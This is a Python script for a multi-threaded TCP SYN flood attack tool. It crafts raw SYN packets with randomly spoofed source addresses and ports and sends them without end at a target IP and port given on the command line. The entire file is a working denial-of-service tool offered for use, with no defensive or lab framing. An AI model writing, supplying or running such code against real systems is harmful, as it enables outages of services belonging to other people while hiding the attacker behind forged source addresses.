#!/usr/bin/env python3
import socket
import random
import struct
import threading

PRINT_PACKETS = False  # Set to True to enable print statements in attack loop

def calculate_checksum(data):
    """
    Calculate TCP checksum (RFC 793)
    """
    if len(data) % 2 != 0:
        data += b'\x00'  # Pad with zero if odd length
    
    checksum = 0
    for i in range(0, len(data), 2):
        word = (data[i] << 8) + data[i+1]
        checksum += word
    
    checksum = (checksum >> 16) + (checksum & 0xffff)
    checksum += checksum >> 16
    return ~checksum & 0xffff

def create_raw_syn_packet(target_ip, target_port):
    """
    Create a raw SYN packet with random source IP and port
    """
    # Randomize source IP and port
    src_ip = ".".join(map(str, (random.randint(1, 254) for _ in range(4))))
    src_port = random.randint(1024, 65535)
    
    # IP header fields
    ip_ver = 4
    ip_ihl = 5
    ip_tos = 0
    ip_tot_len = 0  # kernel will fill this
    ip_id = random.randint(1, 65535)
    ip_frag_off = 0
    ip_ttl = 64
    ip_proto = socket.IPPROTO_TCP
    ip_check = 0  # kernel will fill this
    ip_saddr = socket.inet_aton(src_ip)
    ip_daddr = socket.inet_aton(target_ip)
    
    ip_ihl_ver = (ip_ver << 4) + ip_ihl
    
    # TCP header fields
    tcp_source = src_port
    tcp_dest = target_port
    tcp_seq = random.randint(0, 4294967295)
    tcp_ack_seq = 0
    tcp_doff = 5  # Data offset (5 * 4 = 20 bytes)
    tcp_flags = 0x02  # SYN flag
    tcp_window = socket.htons(5840)
    tcp_check = 0
    tcp_urg_ptr = 0
    
    tcp_offset_res = (tcp_doff << 4) + 0
    
    # Pack the TCP header (without checksum)
    tcp_header = struct.pack('!HHLLBBHHH', 
                           tcp_source, tcp_dest,
                           tcp_seq, tcp_ack_seq,
                           tcp_offset_res, tcp_flags,
                           tcp_window, tcp_check,
                           tcp_urg_ptr)
    
    # Pseudo header for checksum calculation
    pseudo_header = struct.pack('!4s4sBBH',
                              ip_saddr, ip_daddr,
                              0, ip_proto,
                              len(tcp_header))
    
    # Calculate checksum
    tcp_check = calculate_checksum(pseudo_header + tcp_header)
    
    # Repack with correct checksum
    tcp_header = struct.pack('!HHLLBBH',
                           tcp_source, tcp_dest,
                           tcp_seq, tcp_ack_seq,
                           tcp_offset_res, tcp_flags,
                           tcp_window) + struct.pack('H', tcp_check) + struct.pack('!H', tcp_urg_ptr)
    
    # Final IP packet
    packet = struct.pack('!BBHHHBBH4s4s',
                        ip_ihl_ver, ip_tos,
                        ip_tot_len, ip_id,
                        ip_frag_off, ip_ttl,
                        ip_proto, ip_check,
                        ip_saddr, ip_daddr) + tcp_header
    
    return packet

def syn_flood(target_ip, target_port):
    """
    Launch SYN flood attack indefinitely until interrupted
    """
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
        i = 0
        while True:
            packet = create_raw_syn_packet(target_ip, target_port)
            s.sendto(packet, (target_ip, 0))
            if PRINT_PACKETS:
                i += 1
                print(f"[+] Sent {i} SYN packet (Thread: {threading.current_thread().name})")
    except KeyboardInterrupt:
        print(f"\n[+] Attack stopped by user in thread {threading.current_thread().name}.")
    except Exception as e:
        print(f"[-] Error in thread {threading.current_thread().name}: {e}")
    finally:
        if 's' in locals():
            s.close()

if __name__ == "__main__":
    import argparse
    parser = argparse.ArgumentParser(description="TCP SYN Flood Attack Tool (Multi-threaded)")
    parser.add_argument("target_ip", help="Target IP address")
    parser.add_argument("target_port", type=int, help="Target port number")
    parser.add_argument("-t", "--threads", type=int, default=10, help="Number of threads (default: 10)")
    args = parser.parse_args()
    print(f"[+] Starting SYN flood attack on {args.target_ip}:{args.target_port} with {args.threads} threads (Press Ctrl+C to stop)")
    threads = []
    for n in range(args.threads):
        thread = threading.Thread(target=syn_flood, args=(args.target_ip, args.target_port), name=f"FloodThread-{n+1}", daemon=True)
        thread.start()
        threads.append(thread)
    try:
        while True:
            pass
    except KeyboardInterrupt:
        print("\n[+] Attack stopped by user.")